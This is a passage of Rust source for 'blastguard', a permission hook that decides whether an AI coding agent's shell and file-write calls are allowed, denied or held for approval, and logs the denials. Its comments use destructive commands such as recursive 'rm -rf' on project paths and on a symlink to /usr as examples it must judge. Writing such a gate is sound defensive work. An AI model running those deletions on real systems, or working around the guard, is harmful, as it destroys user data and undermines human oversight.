            judge_pipeline_overlay(&PipelineOverlayFacts::over(
                overlay_site::FORMER_ASK,
                &reason,
            )),
            blocklog::DecisionKind::AskHardenedToDeny,
        ),
        other => (other, kind),
    };

    // A main-session Deny of a Bash call may be the re-run of a relayed
    // subagent Ask (backlog b72b1c4d): record it on the matching entry. The
    // verdict is already fixed; this can only append a line to its reason.
    let annotation = match &decision {
        Decision::Deny(reason) => relay_denial_annotation(reason, input),
        _ => None,
    };
    emit_line_annotated(
        decision,
        input,
        actor,
        annotation.as_deref(),
        lc.source(raw, kind),
    );
}

/// Record a main-session `Deny` on the relay entry whose `cwd` and command are
/// byte-identical to this call's ([`relay::mark_denied`]) and return the line
/// appended to the printed reason.
///
/// `None` when the call is not a parsed Bash command or no entry matched (an
/// absent queue included). A queue that cannot be read or written, or a panic
/// while doing so, records NOTHING (an undetermined match never marks an
/// entry) and is annotated as a warning, so the failure to record is visible
/// where the agent reads the deny. Runs after the verdict is decided and
/// cannot change it.
fn relay_denial_annotation(deny_reason: &str, input: Option<&HookInput>) -> Option<String> {
    let input = input?;
    let command = bash_command(input)?;
    let session = relay::session_of(&input.session_id);
    let cwd = input.cwd.clone();
    let dir = relay::relay_dir();
    let reason = deny_reason.to_string();
    let marked = std::panic::catch_unwind(move || {
        relay::mark_denied(&dir, &session, &cwd, &command, &reason)
    });
    match marked {
        Ok(Ok(None)) => None,
        Ok(Ok(Some(id))) => Some(format!(
            "\n\nblastguard relay: this is the re-run of relayed subagent Ask {id}; the denial is \
             recorded on it. It stays pending on this session's Stop until you record the outcome \
             with `askrelay dismiss {id} --reason \"<why>\"` (and tell the subagent)."
        )),
        Ok(Err(why)) => Some(format!(
            "\n\nblastguard relay: WARNING could not check or record whether this denied call is \
             the re-run of a relayed subagent Ask ({why}); nothing was recorded."
        )),
        Err(_) => Some(
            "\n\nblastguard relay: WARNING could not check or record whether this denied call is \
             the re-run of a relayed subagent Ask (internal error while reading the relay \
             queue); nothing was recorded."
                .to_string(),
        ),
    }
}

/// What the block log needs beyond the decision: the raw stdin payload (the
/// only complete description of the blocked call) and how the printed
/// decision was reached.
struct BlockSource<'a> {
    raw: &'a str,
    kind: blocklog::DecisionKind,
    /// The call's learning shape key, recorded as the record's `shape`.
    shape: Option<&'a str>,
    /// The printed `Deny` came from the learned table.
    learned: bool,
}

/// What the learning layer ([`learned_overlay`]) established about the call,
/// carried to the block record.
#[derive(Default)]
struct LearnCtx {
    shape: Option<String>,
    learned: bool,
}

impl LearnCtx {
    fn source<'a>(&'a self, raw: &'a str, kind: blocklog::DecisionKind) -> BlockSource<'a> {
        BlockSource {
            raw,
            kind,
            shape: self.shape.as_deref(),
            learned: self.learned,
        }
    }
}

/// Record the block, print the decision, then record telemetry.
///
/// `annotation` is appended to the PRINTED reason only. The violation ledger
/// records the unannotated reason, so its rule id (`rule_id::rule_id`, a
/// `contains` classifier) cannot be moved by the annotation's wording. An
/// `Allow` is never annotated, never recorded, and prints nothing.
///
/// # Order
///
/// The verdict is fixed before anything here runs. The block-log record
/// ([`record_block`]) is written BEFORE the print so that a failure to write
/// it can be surfaced in the printed reason itself (user ruling 2026-11-14:
/// 「止めたなら止めた責任をとる」 — an unrecorded block must say so, where the
/// agent reads it). It cannot change the verdict: every outcome, a panic
/// included, is at most an extra paragraph of reason text. The overwatch
/// ledger write stays AFTER the print (see [`emit`]).
fn emit_line_annotated(
    decision: Decision,
    input: Option<&HookInput>,
    actor: &str,
    annotation: Option<&str>,
    source: BlockSource<'_>,
) {
    // Belt for the 2026-12-04 Ask eradication: `emit` already converts every
    // Ask; should one reach the printer anyway it is denied here, never printed.
    let decision = match decision {
        Decision::Ask(reason) => judge_pipeline_overlay(&PipelineOverlayFacts::over(
            overlay_site::FORMER_ASK,
            &reason,
        )),
        other => other,
    };
    let printed = match (&decision, annotation) {
        (Decision::Deny(r), Some(a)) => Decision::Deny(format!("{r}{a}")),
        (Decision::Ask(r), Some(a)) => Decision::Ask(format!("{r}{a}")),
        _ => decision.clone(),
    };
    let (decision_word, printed_reason, base_reason) = match (&printed, &decision) {
        (Decision::Deny(p), Decision::Deny(b)) => ("deny", p.as_str(), b.as_str()),
        (Decision::Ask(p), Decision::Ask(b)) => ("ask", p.as_str(), b.as_str()),
        _ => return, // Allow → record nothing, print nothing.
    };
    let rid = rule_id::rule_id(base_reason);
    // A learned Deny keeps `original_decision: ask` and its own kind; if the
    // repeat downgrade turned it into an Ask, the downgrade kind stands.
    let kind = if source.learned && decision_word == "deny" {
        blocklog::DecisionKind::Learned
    } else {
        source.kind
    };
    let block = blocklog::Block {
        decision: decision_word,
        kind,
        actor,
        system_harm: decision.is_system_harm(),
        reason: printed_reason,
        rule_id: rid,
        blastguard_version: env!("CARGO_PKG_VERSION"),
        shape: source.shape,
    };
    let unrecorded = record_block(source.raw, input.is_some(), &block);
    let printed = match (printed, unrecorded) {
        (Decision::Deny(r), Some(n)) => Decision::Deny(format!("{r}{n}")),
        (Decision::Ask(r), Some(n)) => Decision::Ask(format!("{r}{n}")),
        (p, _) => p,
    };
    let Some(line) = hookio::decision_line(&printed) else {
        return; // unreachable: `printed` is a Deny or an Ask here.
    };

    // The decision reaches Claude Code here. Nothing below can retract it.
    println!("{line}");

    // Fail-soft fleet violation record for overwatch's cross-task
    // correlated-error detection. Asks are recorded too — a recurring ask is
    // the signal that some real construct is going unanalysed.
    //
    // A payload we could not parse has no `HookInput` to attribute to, so it is
    // simply not recorded; inventing a task key for it would pollute the
    // recurrence signature with a synthetic one.
    if let (Some(input), Decision::Deny(reason) | Decision::Ask(reason)) = (input, &decision) {
        let kind = if decision.is_deny() { "deny" } else { "ask" };
        let system_harm = decision.is_system_harm();
        let _ = hook::catch_and_log("blastguard-violation-record", || {
            record_violation(input, reason, kind, actor, system_harm)
        });
    }
}

/// Hand the decision back to the human when this gate has already refused this
/// exact effect in this session.
///
/// # The ruling
///
/// 「ユーザの指示を2度やぶるgateはいらない。2度目はaskせよ」 (operator,
/// 2026-09-18). A first `Deny` tells the user something they had not weighed. A
/// second `Deny` for the same effect, after they have read the reason and asked
/// again, adds nothing — it just substitutes the gate's judgement for theirs.
/// That 2026-09-18 ruling originally turned the repeat into an `Ask`. Since the
/// Ask eradication ruling (2026-12-04, 「permissionのAskは自律運用の邪魔なので
/// 根絶したい」) the repeat site's rule (`overlay-repeat-stays-deny`) keeps it a
/// `Deny` with an added note; no `Ask` is ever produced here. The repeat is
/// still recognised (ledger lookup) so the reason can say it is a repeat.
///
/// # What this may and may not do
///
/// `Deny` is the only variant it touches. `Ask` and `Allow` return untouched,
/// so this can never make a verdict *stricter*, and it can never manufacture an
/// `Allow` — the weakest thing it produces is a `Deny` (never an `Ask`, since
/// 2026-12-04). The escalation `Ask` → `Deny` has no path through here at all.
///
/// # System harm is never downgraded (user ruling 2026-11-07)
///
/// 「いかなる理由であれシステムに害になるコマンドはdenyすべし」/「1は絶対にdenyで
/// いい」: a `Deny` whose reason carries [`blastguard::model::SYSTEM_HARM_MARK`]
/// ([`Decision::is_system_harm`]) is returned unchanged on every repeat. Every
/// other `Deny` keeps the downgrade above.
///
/// # Fail-closed (CLAUDE.md §3)
///
/// [`harness_core::repeat::must_yield`] answers `false` for both "first time"
/// and "could not tell" — an unset session id, an unwritable ledger, an IO
/// error. A ledger that cannot answer therefore leaves the `Deny` exactly as it
/// was; "I did not check" never reads as "the user already saw this".
fn downgrade_on_repeat(input: Option<&HookInput>, decision: Decision) -> Decision {
    let Decision::Deny(reason) = &decision else {
        return decision;
    };
    // User ruling 2026-11-07 (「1は絶対にdenyでいい」): a command that harms the
    // system stays Deny on every request. See `model::SYSTEM_HARM_MARK`. The
    // repeat site's rules (`overlay-repeat-system-harm-stays-deny`) keep it a
    // Deny; this early return only spares the ledger lookup (it leaves the
    // verdict as it came).
    if decision.is_system_harm() {
        return decision;
    }
    let Some(input) = input else {
        // No parsed payload means no effect to identify, and an unidentifiable
        // effect cannot be shown to be a repeat of anything.
        return decision;
    };
    let fingerprint = repeat_fingerprint(input, reason);
    if !harness_core::repeat::must_yield("blastguard", &fingerprint) {
        return decision;
    }
    judge_pipeline_overlay(&PipelineOverlayFacts::over(
        overlay_site::REPEAT_REFUSAL,
        reason,
    ))
}

/// The identity of "the same refusal again".
///
/// Built from the tool, its primary target and the deny reason rather than the
/// whole `tool_input`: a `Write` carries its file *content*, and keying on that
/// would make every retyped byte a brand-new finding, so the second attempt at
/// the same file would never register as a repeat. Including the reason keeps
/// two different rules firing on one path distinguishable — clearing one must
/// not silently clear the other.
fn repeat_fingerprint(input: &HookInput, reason: &str) -> String {
    let target = bash_command(input)
        .or_else(|| {
            input
                .tool_input
                .as_ref()
                .and_then(|t| t.get("file_path"))
                .and_then(|v| v.as_str())
                .map(str::to_string)
        })
        .unwrap_or_default();
    format!("{}\u{1}{}\u{1}{}", input.tool_name, target, reason)
}

/// Run the detector with a panic barrier.
///
/// A panic here used to be swallowed into a silent exit 0, and a silent exit 0
/// IS an allow — so any crash in the analyser allowed the command it had just
/// failed to analyse. Catching it and returning a deny turns the crash into an
/// ordinary, attributable verdict (a deny with the internal-error reason)
/// instead of a fail-open.
///
/// `catch_unwind` is sound here because the closure borrows only `input` and the
/// detector holds no cross-call mutable state that a half-finished analysis
/// could leave inconsistent — the per-command analysis budget is re-seeded at
/// entry to `detect`, not carried between calls.
fn analyse(input: &HookInput, driver: bool) -> Decision {
    analyse_with_diff(input, driver).0
}

/// [`analyse`] plus the shadow diff (legacy vs declarative engine), if any.
fn analyse_with_diff(
    input: &HookInput,
    driver: bool,
) -> (Decision, Option<blastguard::shadow::ShadowDiff>) {
    let tool = input.tool_name.clone();
    let tool_input = input.tool_input.clone();
    // Built OUTSIDE the barrier deliberately: it touches the filesystem
    // (`canonicalize`) and the environment, and neither belongs inside the
    // catch_unwind whose job is to convert an ANALYSIS crash into a deny.
    // `safe_roots` itself cannot panic — every fallible step is an
    // `Option`/`Result` resolved to the restrictive side — and if it somehow
    // did, `run_verdict_guarded`'s outer barrier blocks the call (exit 2).
    let scope = safe_roots(input);
    // A live `/flow` driver session (user ruling 2026-11-21) trusts the
    // program files in its own scratchpad and under its own worktree's
    // `target/` (Table B.5); the worktree is the repo root of the payload cwd.
    // It also trusts the rolled-out plugin bins directly in
    // `$HOME/.claude/plugins/cache/yukineko/<plugin>/<version>/bin/` (user
    // ruling 2026-11-21, 「cache bin を信頼」), derived from the canonical HOME
    // `safe_roots` already holds.
    let scope = if driver {
        let root = real_path(input.cwd.trim())
            .and_then(|c| blastguard::flow_driver::repo_root(std::path::Path::new(&c)))
            .and_then(|r| r.to_str().map(str::to_string));
        scope.with_driver_programs(&input.session_id, root.as_deref())
    } else {
        scope
    };
    let result = std::panic::catch_unwind(move || {
        blastguard::shadow::detect_scoped_with_diff(&tool, tool_input.as_ref(), &scope)
    });
    let (decision, diff) = match result {
        Ok(pair) => pair,
        Err(_) => (
            judge_pipeline_overlay(&PipelineOverlayFacts::at(overlay_site::INTERNAL_ERROR)),
            None,
        ),
    };
    (varexp_overlay(input, decision), diff)
}

/// The variable-expansion ban (user ruling 2026-12-01, [`harness_core::shellexp`]):
/// a Bash command that [`harness_core::shellexp::scan_command`] finds
/// `Forbidden` is denied whatever the analyser said. An analyser `Deny` is
/// kept as is (it already blocks, and may carry the system-harm mark). A Bash
/// payload whose `command` cannot be read is left to the analyser, which
/// already refuses it (`UNREADABLE_OPERAND`).
fn varexp_overlay(input: &HookInput, decision: Decision) -> Decision {
    if input.tool_name != "Bash" || matches!(decision, Decision::Deny(_)) {
        return decision;
    }
    let Some(cmd) = input
        .tool_input
        .as_ref()
        .and_then(|v| v.get("command"))
        .and_then(|c| c.as_str())
    else {
        return decision;
    };
    // d83ff7b3 (ruling 2026-12-02): words inside a quoted heredoc body that is
    // inert data written to a file are not shell re-entry words. Only that rule
    // reads the view; every `$` is still judged on the whole command
    // (ruling 2026-12-04).
    //
    // User ruling 2026-12-05 (「nodeやadbも通して」, 「両方常に Allow」): a `<(…)`
    // handed to a bare `node` / `nodejs` is not banned. Each such `node <(` is
    // rewritten to `node (` and the command is scanned AGAIN, so a `$` or any
    // other process substitution elsewhere in the line is still `Forbidden`.
    let mut text = cmd.to_string();
    let mut rewrites = 0usize;
    loop {
        let view = blastguard::detect::inert_heredoc_view(&text);
        match harness_core::shellexp::scan_command_with_reentry_text(&text, view.as_deref()) {
            harness_core::shellexp::Scan::Clean => return decision,
            harness_core::shellexp::Scan::Forbidden(why) => {
                if why.starts_with("process substitution `<(`") && rewrites < 64 {
                    if let Some(next) =
                        blastguard::var_expansion_ban_call::rewrite_node_proc_subst(&text)
                    {
                        text = next;
                        rewrites += 1;
                        continue;
                    }
                }
                return blastguard::var_expansion_ban_call::forbidden(&why);
            }
        }
    }
}

/// Append a shadow diff to `~/.blastguard/shadow/diffs.jsonl` (no env override).
/// A failure — including an unreadable HOME — is shown on stderr and never
/// changes the verdict.
fn record_shadow_diff(diff: &blastguard::shadow::ShadowDiff) {
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs().to_string())
        .unwrap_or_else(|_| "unknown".to_string());
    let line = diff.to_jsonl_line(&ts);
    let res = match std::env::var("HOME") {
        Ok(h) if !h.trim().is_empty() => blastguard::shadow::append_diff_line(
            &std::path::Path::new(&h).join(".blastguard/shadow"),
            &line,
        ),
        _ => Err("HOME is not set; cannot locate ~/.blastguard/shadow".to_string()),
    };
    if let Err(e) = res {
        eprintln!("{}", blastguard::shadow::write_failure_message(&e));
    }
}

/// The session's location model: which trees this session may destroy things
/// INSIDE without a flat refusal.
///
/// Only the binary can build this — it is the only part of the crate that may
/// read the environment or the filesystem. Everything it passes is a fact about
/// the session, never about the command being judged:
///
///   * the PreToolUse payload's `cwd` — where the session is working (a git
///     worktree, typically);
///   * `CLAUDE_PROJECT_DIR` — the project root Claude Code exports to every
///     hook, which differs from `cwd` in a worktree session and is equally
///     legitimate;
///   * `HOME` — never a root itself: [`SafeRoots::new`] REFUSES to treat the
///     home directory as one, and derives from it only the worktree storage
///     root `$HOME/.condukt/worktrees`. Recursive rm strictly inside a
///     worktree storage root is Allow (user ruling, backlog 873651b9) only
///     when the root currently exists as a real directory with no symlink
///     below its anchor, the whole command is bare `rm`/`cd` segments, no
///     word of any `rm` segment has a `..` component (`scope` collapses `..`
///     lexically before resolving symlinks, so `lnk/../x` would be judged
///     where the kernel does not delete), the RAW `cwd` below (and the raw
///     `CLAUDE_PROJECT_DIR`, when absolute) has no `..` / `.` component and
///     the cwd is absolute — checked by [`SafeRoots::new`] on the value passed
///     here, before it normalises anything — and — if any `cd` is present —
///     every `rm` operand is absolute (a `cd` may fail or run in a subshell,
///     so a relative operand after it is not judged against the runtime cwd).
///     This is not a claim that bare `rm`/`cd`
///     is safe in general; see `scope`'s module doc ("What actually stops
///     each escape") for which check closes which case and what stays open;
///   * `TMPDIR` — added to the fixed temp roots. Note the asymmetry that makes
///     this sound: reading `$TMPDIR` out of the hook's own environment is not
///     the same act as expanding the literal string `$TMPDIR` found in a
///     command, which `scope` always refuses to do.
///
/// The same inputs also give the deletion principle (backlog 3aa215e1,
/// `blastguard::deletion`) its temp roots (`/tmp`, `/private/tmp`, `TMPDIR`)
/// and cache roots (`$HOME/.cache`, `$HOME/Library/Caches`) — each only when it
/// is a real, non-symlinked directory right now — and this function attaches
/// the git work-tree probe (`reversible::probe_tree`) that its project classes
/// need, plus the absent-path index probe (`reversible::probe_absent_path`)
/// the `git checkout -- <pathspec>` verdict uses for a path missing on disk.
/// Recursive rm strictly inside them is Allow under the same
/// whole-command conditions as the worktree Allow plus a few more (plain
/// options-then-operands; an operand spelled with `.`/`..` components is
/// judged only after they are resolved physically, GH #1661); see
/// `deletion`'s module doc.
///
/// A missing or empty `cwd` yields a model with only the temp roots in it, and
/// an unresolvable one yields no model at all — both of which simply keep the
/// pre-0.2.51 verdicts.
fn safe_roots(input: &HookInput) -> SafeRoots {
    let cwd = input.cwd.trim();
    let project = std::env::var("CLAUDE_PROJECT_DIR").ok();
    let home = std::env::var("HOME").ok();
    let tmpdir = std::env::var("TMPDIR").ok();
    blastguard::main_tree::set(main_tree_fact(cwd));
    SafeRoots::new(
        if cwd.is_empty() { None } else { Some(cwd) },
        project.as_deref(),
        home.as_deref(),
        tmpdir.as_deref(),
        Some(real_path),
    )
    .with_git_tree_probe(blastguard::reversible::probe_tree)
    .with_git_absent_probe(blastguard::reversible::probe_absent_path)
    .with_git_restore_probe(blastguard::reversible::probe_restore_content)
}

/// Where `cwd` sits relative to the repository's main checkout (first entry of
/// `git worktree list --porcelain`). No `.git` entry on the way up from `cwd`
/// (not in a repo): `NotLinked`. Inside a repo, a git that fails, times out or
/// prints something unparsable is `Undetermined` (refused by the main-tree
/// rule); the own worktree is the longest listed entry holding cwd.
fn main_tree_fact(cwd: &str) -> blastguard::main_tree::MainTreeFact {
    use blastguard::main_tree::MainTreeFact as F;
    use harness_core::verdict::Determination;
    if cwd.is_empty() || !cwd.starts_with('/') {
        return F::NotLinked;
    }
    if !std::path::Path::new(cwd)
        .ancestors()
        .any(|a| a.join(".git").symlink_metadata().is_ok())
    {
        return F::NotLinked;
    }
    let mut cmd = std::process::Command::new("git");
    cmd.arg("-C")
        .arg(cwd)
        .args(["worktree", "list", "--porcelain"]);
    let list =
        match harness_core::boundary::run_with_timeout(&mut cmd, std::time::Duration::from_secs(3))
        {
            Determination::Known(o) => match o.stdout_on_success() {
                Determination::Known(s) => s,
                Determination::Undetermined(_) => return F::Undetermined,
            },
            Determination::Undetermined(_) => return F::Undetermined,
        };
    let paths: Vec<String> = list
        .lines()
        .filter_map(|l| l.strip_prefix("worktree "))
        .filter_map(real_path)
        .collect();
    let (Some(main), Some(cwd_real)) = (paths.first().cloned(), real_path(cwd)) else {
        return F::Undetermined;
    };
    let holds = |p: &&String| cwd_real == **p || cwd_real.starts_with(&format!("{p}/"));
    let Some(own) = paths.iter().filter(holds).max_by_key(|p| p.len()).cloned() else {
        return F::Undetermined;
    };
    if own == main {
        return F::NotLinked;
    }
    let others = paths
        .into_iter()
        .filter(|p| *p != own && *p != main)
        .collect();
    let own_admin = own_admin_dir(cwd, &main);
    F::Linked {
        main,
        own,
        others,
        own_admin,
    }
}

/// Canonical own-worktree admin dir (`git rev-parse --absolute-git-dir` in
/// `cwd`), accepted only when it is a direct child of `<main>/.git/worktrees/`.
/// Any failure yields `None`, which grants no exemption.
fn own_admin_dir(cwd: &str, main: &str) -> Option<String> {
    use harness_core::verdict::Determination;
    let mut cmd = std::process::Command::new("git");
    cmd.arg("-C")
        .arg(cwd)
        .args(["rev-parse", "--absolute-git-dir"]);
    let Determination::Known(o) =
        harness_core::boundary::run_with_timeout(&mut cmd, std::time::Duration::from_secs(3))
    else {
        return None;
    };
    let Determination::Known(out) = o.stdout_on_success() else {
        return None;
    };
    let admin = real_path(out.trim())?;
    let name = admin.strip_prefix(&format!("{main}/.git/worktrees/"))?;
    if name.is_empty() || name.contains('/') {
        return None;
    }
    Some(admin)
}

/// Resolve `path` to its real path — symlinked components included — WITHOUT
/// requiring that `path` itself exists.
///
/// `std::fs::canonicalize` fails outright on a missing path, and a destructive
/// target that does not exist is completely ordinary (`rm -rf target` in a
/// freshly cloned tree). So this canonicalises the deepest EXISTING ancestor and
/// re-attaches the components below it: the symlink question is answered for
/// every component that exists, which is every component that could redirect
/// the operation somewhere else.
///
/// `None` on failure, which `scope` reads as `Undetermined` — i.e. the caller
/// keeps its Deny. Notable consequences, both on the restrictive side:
///
///   * a FINAL component that is itself a symlink is resolved to its target, so
///     `rm -rf link-to-usr` is judged at `/usr` even though deleting a symlink
///     does not touch what it points at. That over-denies (`rm` of a symlink
///     inside the project reads as leaving the tree), which is exactly the
///     direction this crate errs in, and is no worse than the flat Deny that
///     shape had before;
///   * a path whose every ancestor is unreadable resolves to nothing and stays
///     refused.
fn real_path(path: &str) -> Option<String> {
    let mut cur = collapse_dotdot_after_missing(std::path::Path::new(path));
    let mut tail: Vec<std::ffi::OsString> = Vec::new();
    // Each iteration pops exactly one component, so this terminates at `/`.
    loop {
        if let Ok(real) = cur.canonicalize() {
            let mut out = real;
            for name in tail.iter().rev() {
                out.push(name);
            }
            return out.to_str().map(str::to_string);
        }
        let name = cur.file_name()?.to_os_string();
        if !cur.pop() {
            return None;
        }
        tail.push(name);
    }
}

/// Collapse `X/..` where `X` provably does not exist (`lstat` answers
/// `NotFound`): a component that does not exist cannot be a symlink, so the
/// lexical collapse is exact. Without it the re-attach loop in [`real_path`]
/// reaches a path ending in `..` (no `file_name`) and gives up, so a
/// `.github/x/../workflows/ci.yml` spelling was refused as unresolvable
/// (backlog 5e3cfe96). Every other `..` is kept as is: an existing component
/// (possibly a symlink) or any other `lstat` error is NOT collapsed.
fn collapse_dotdot_after_missing(path: &std::path::Path) -> std::path::PathBuf {
    use std::path::Component;
    let mut acc = std::path::PathBuf::new();
    for comp in path.components() {
        match comp {
            Component::ParentDir => {
                let missing = matches!(
                    std::fs::symlink_metadata(&acc),
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound
                );
                if missing && acc.file_name().is_some() {
                    acc.pop();
                } else {
                    acc.push("..");
                }
            }
            other => acc.push(other.as_os_str()),
        }
    }
    acc
}

/// Append a `ViolationEvent` for this denial to overwatch's project-scoped
/// violations.jsonl. A failed append does not change the verdict, but it is
/// reported on stderr rather than dropped. `reason` is free text (may embed a
/// variable path/target) — `rule_id::rule_id` normalizes it to a stable
/// discriminator before it becomes the violation signature.
fn record_violation(input: &HookInput, reason: &str, kind: &str, actor: &str, system_harm: bool) {
    let target = input.target();
    let task_key = match &target {
        Some(t) => format!("{}:{}", input.tool_name, t),
        None => input.tool_name.clone(),
    };
    let raw = overwatch::violation::RawViolation {
        rule_id: Some(rule_id::rule_id(reason)),
        ..Default::default()
    };
    let command = if input.tool_name == "Bash" {
        input
            .tool_input
            .as_ref()
            .and_then(|ti| ti.get("command"))
            .and_then(|c| c.as_str())
            .map(str::to_string)
    } else {
        None
    };
    let event = overwatch::violation::build_event(
        overwatch::violation::ViolationSource::Blastguard,
        &raw,
        task_key,
        input.session_key(),
        overwatch::store::now(),
        Some(reason.to_string()),
    );
    let cwd = input.cwd_or_current();
    match event {
        Some(mut event) => {
            event.decision = Some(kind.to_string());
            event.tool = Some(input.tool_name.clone());
            event.command = command;
            event.target = input.target();
            event.cwd = Some(input.cwd.clone());
            event.actor = Some(actor.to_string());
            event.system_harm = Some(system_harm);
            // The verdict itself is unaffected, but a lost record must not be
            // silent: overwatch reads this ledger as "what blastguard denied"
            // (backlog f738a79a).
            if let Err(e) = overwatch::store::append_violation(&cwd, &event) {
                eprintln!(
                    "blastguard: WARNING could not record the `{}` violation in the overwatch \
                     violation ledger: {e}. This denial is NOT represented there.",
                    event.signature
                );
            }
        }
        None => eprintln!(
            "blastguard: WARNING this denial produced no violation event (blank rule id), \
             so it is NOT recorded in the overwatch violation ledger."
        ),
    }
}

/// Where the approval memory lives.
///
/// `BLASTGUARD_APPROVALS_DIR` overrides it. That override is not a convenience:
/// the anti-vacuity control in `tests/approval_memory.rs` that proves the store
/// is actually being consulted works by pointing a second run at a DIFFERENT
/// store and requiring the ask to come back, which is unwritable without it.
fn memo_dir() -> std::path::PathBuf {
    if let Ok(dir) = std::env::var("BLASTGUARD_APPROVALS_DIR") {
        if !dir.trim().is_empty() {
            return std::path::PathBuf::from(dir.trim());
        }
    }
    harness_core::config::base_dir("blastguard").join("approvals")
}

/// The Bash command line this payload describes, if it describes one.
///
/// The memory covers `Bash` only. `Edit`/`Write`/`MultiEdit` are deliberately
/// excluded: their "parameters" include the new file CONTENT, so an approval
/// keyed on the effect would be single-use by construction and the store would
/// grow one dead entry per edit. The repetitive asking the user reported was
/// about commands — 「taintguard はbashコマンドそのものを検出していた」 — so
/// that is the scope, and the narrower scope is the restrictive one.
fn bash_command(input: &HookInput) -> Option<String> {
    if input.tool_name != "Bash" {
        return None;
    }
    let command = input.tool_input.as_ref()?.get("command")?.as_str()?;
    if command.trim().is_empty() {
        return None;
    }
    Some(command.to_string())
}

/// Downgrade an `Ask` this session has already answered, and stash the pending
/// fingerprint for the ones it has not.
///
/// # What this may and may not do
///
/// It matches on `Decision::Ask` and returns every other variant untouched, so
/// a `Deny` is structurally out of reach — not "not currently downgraded", but
/// unreachable from this function's only mutating arm. It also never produces
/// anything stricter than what it was given: an unreadable store or an
/// unfingerprintable command returns the original `Ask` verbatim.
///
/// # Why this runs BEFORE `emit`'s hardening
///
/// `emit` hardens `Ask` → `Deny` when no human can answer
/// ([`interactive::ask_available`]). Consulting the memory first means a
/// headless run CAN be allowed by a human's earlier approval — which is the
/// point of the feature (the agent-driven sessions are the ones drowning in
/// unanswerable asks), and is not a weakening of the headless posture in the
/// direction that matters: the approval is still evidence of a human decision
/// about this exact effect, taken in an interactive session, invalidated the
/// moment the parameters or the targets move.
fn consult_memory(input: &HookInput, decision: Decision) -> Decision {
    let Decision::Ask(reason) = decision else {
        // Allow and Deny are returned as-is. The memory has no upgrade path and
        // no override path.
        return decision;
    };
    let Some(command) = bash_command(input) else {
        return Decision::Ask(reason);
    };
    let scope = safe_roots(input);
    let fingerprint = match approve::fingerprint(&input.tool_name, &command, &scope, probe_target) {
        harness_core::verdict::Determination::Known(fp) => fp,
        // Not fingerprintable — an expansion, quoting, or an operand that left
        // the tree. No approval can apply, so the ask stands.
        harness_core::verdict::Determination::Undetermined(_) => return Decision::Ask(reason),
    };
    let store = approve::Store::open(memo_dir());
    if store.lookup(&fingerprint).is_approved() {
        return Decision::Allow;
    }
    // Not approved (or the store could not say). Ask — and leave behind what
    // the human is about to look at, so a `PostToolUse` can promote it if they
    // say yes. A failure to stash costs nothing but another ask.
    let _ = hook::catch_and_log("blastguard-approval-pending", || {
        let _ = store.put_pending(
            &approve::command_key(&input.tool_name, &command),
            &fingerprint,
            &command,
        );
    });
    Decision::Ask(reason)
}

/// `blastguard record-approval` — the `PostToolUse` half.
///
/// The tool having RUN is the evidence a human approved it: a `Deny` never
/// reaches `PostToolUse` at all, and an `Ask` the human refused never runs. So
/// this promotes the pending fingerprint `consult_memory` stashed, without
/// needing to know (and without being able to know) what the human clicked.
///
/// It records regardless of whether the command SUCCEEDED. Approval is about
/// permission, not about exit status: a human who approved `chmod -R 755 sub`
/// approved it whether or not it worked.
fn record_approval() {
    let raw = hook::read_stdin();
    if raw.trim().is_empty() {
        return;
    }
    let Some(input) = HookInput::parse(&raw) else {
        return;
    };
    let Some(command) = bash_command(&input) else {
        return;
    };
    let key = approve::command_key(&input.tool_name, &command);
    // `promote` is a no-op when nothing is pending, which is the ordinary case:
    // most tool calls were allowed outright and were never asked about.
    let _ = approve::Store::open(memo_dir()).promote(&key);
}

/// How much of a file is read to fingerprint its contents.
///
/// A cap is needed because this runs inside a 10-second hook timeout, and it
/// resolves to the RESTRICTIVE side: a file larger than this is `Undetermined`,
/// so the command is not approvable rather than being approved on the strength
/// of a partial read. 64 MiB is far above any config or script a gate command
/// touches.
const MAX_HASHED_BYTES: u64 = 64 * 1024 * 1024;

/// The injected [`approve::TargetProbe`]: what is at `path` right now?
///
/// `absent` for a missing target, `file:<sha256>` for a regular file, and
/// `dir:<sha256>` for a directory, whose hash covers its whole tree (see
/// [`probe_directory`]). Anything that cannot be fully described is
/// `Undetermined`.
///
/// Read in fixed-size chunks rather than into one buffer, per the repository's
/// data-loading rule — the size cap bounds the work, the chunking bounds the
/// memory.
fn probe_target(path: &str) -> harness_core::verdict::Determination<String> {
    use harness_core::verdict::Determination;

    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            // Absent is a KNOWN state, not an unknown one: `rm -rf target` in a
            // fresh clone is ordinary, and "the target does not exist" is a
            // perfectly stable thing to fingerprint. It also means the approval
            // stops applying the moment the target appears.
            return Determination::known("absent".to_string());
        }
        Err(e) => return Determination::undetermined(format!("metadata failed: {e}")),
    };
    if meta.is_dir() {
        // A directory's CONTENTS are hashed (user ruling 2026-09-24, "Hash dir
        // contents", closing CA-blastguard-02). The previous constant `"dir"`
        // meant a standing approval for a directory operand kept auto-allowing
        // after everything inside it had been swapped out, contradicting the
        // `approve` module contract that every resolved target's CONTENT is
        // part of the key. An approval for a directory now expires whenever
        // anything under it changes — that is the contract, not a defect.
        return probe_directory(std::path::Path::new(path));
    }
    if !meta.is_file() {
        // A socket, fifo or device. Not something whose state this can describe.
        return Determination::undetermined("target is neither a file nor a directory".to_string());
    }
    if meta.len() > MAX_HASHED_BYTES {
        return Determination::undetermined(format!(
            "target is {} bytes, above the {MAX_HASHED_BYTES}-byte hashing cap",
            meta.len()
        ));
    }
    let mut hasher = sha2::Sha256::new();
    let mut budget = MAX_HASHED_BYTES;
    if let Err(why) = hash_file_into(std::path::Path::new(path), &mut hasher, &mut budget) {
        return Determination::undetermined(why);
    }
    use sha2::Digest;
    Determination::known(format!("file:{:x}", hasher.finalize()))
}

/// Upper bound on the number of entries (files, directories, symlinks) a
/// directory fingerprint walks. Above it the directory is `Undetermined` — not
/// approvable — rather than fingerprinted from a partial walk.
const MAX_DIR_ENTRIES: usize = 10_000;

/// Feed the bytes of the regular file at `path` into `hasher`, charging them
/// against `budget`. Any read failure, or exceeding the budget, is an `Err`
/// carrying the reason: a partial hash is never reported as a whole one.
fn hash_file_into(
    path: &std::path::Path,
    hasher: &mut sha2::Sha256,
    budget: &mut u64,
) -> Result<(), String> {
    use sha2::Digest;
    use std::io::Read;
    let mut file = std::fs::File::open(path)
        .map_err(|e| format!("open failed for {}: {e}", path.display()))?;
    let mut buf = [0u8; 64 * 1024];
    loop {
